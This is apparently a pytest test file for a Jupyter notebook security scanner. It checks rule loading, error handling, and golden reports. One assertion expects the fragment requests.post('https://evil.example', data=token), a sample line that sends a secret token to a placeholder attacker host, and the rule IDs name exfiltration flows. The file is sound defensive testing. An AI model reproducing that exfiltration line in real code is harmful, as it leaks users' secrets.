import json
from pathlib import Path

import pytest

from scan_core.core.rules.loader import load_rules
from scan_core.services.orchestrator import analyze_file

ROOT = Path(__file__).resolve().parents[1]
NOTEBOOKS = ROOT / "data" / "corpus" / "notebook"
LEAK = NOTEBOOKS / "leak_env.ipynb"


def test_load_rules_reads_base_set():
    rules = load_rules()

    assert rules.weights == {"high": 30.0, "medium": 12.0, "low": 3.0}
    ids = {rule.id for rule in rules.rules}
    assert {
        "flow_read_to_net",
        "flow_read_to_exec",
        "flow_to_dynamic",
        "magic_exec",
        "output_secret",
        "output_xss",
        "markdown_script",
        "dynamic_present",
    } <= ids


def test_unknown_capability_in_rule_raises(tmp_path):
    path = tmp_path / "rules.yaml"
    path.write_text(
        """
schema_version: "1.0"
weights:
  high: 30
  medium: 12
  low: 3
rules:
  - id: broken
    when:
      kind: flow
      sink_capability: NO_SUCH_CODE
    severity: high
    text: "{raw}"
""",
        encoding="utf-8",
    )

    with pytest.raises(ValueError, match="отсутствует в словаре действий"):
        load_rules(path)


def test_flow_read_to_net_gets_high_and_russian_evidence():
    report = analyze_file(LEAK)
    finding = next(item for item in report.findings if item.rule_id == "flow:NET_EXFIL")

    assert finding.severity == "high"
    assert "строка 2" in finding.evidence
    assert "строка 3" in finding.evidence
    assert "READ_ENV" in finding.evidence
    assert "NET_EXFIL" in finding.evidence
    assert finding.confidence == pytest.approx(0.855)
    assert finding.paths[0].minimal_fragment == "requests.post('https://evil.example', data=token)"


def _relative_locations(payload: dict) -> None:
    """Приводит пути в отчёте к виду от корня проекта."""
    root = ROOT.resolve()

    def normalize(location: dict) -> None:
        path = Path(location["file"])
        if not path.is_absolute():
            path = ROOT / path
        location["file"] = path.resolve().relative_to(root).as_posix()

    for finding in payload["findings"]:
        for location in finding["locations"]:
            normalize(location)
        for path in finding["paths"]:
            for location in path["locations"]:
                normalize(location)
            for node in path["nodes"]:
                normalize(node["location"])


def test_golden_reports_are_stable():
    for name in ("leak_env", "magic_exec", "safe_simple"):
        report = analyze_file(NOTEBOOKS / f"{name}.ipynb")
        actual = report.model_dump(mode="json")
        actual.pop("run_id")
        _relative_locations(actual)
        expected = json.loads(
            (ROOT / "tests" / "golden" / f"{name}.json").read_text(encoding="utf-8")
        )

        assert actual == expected
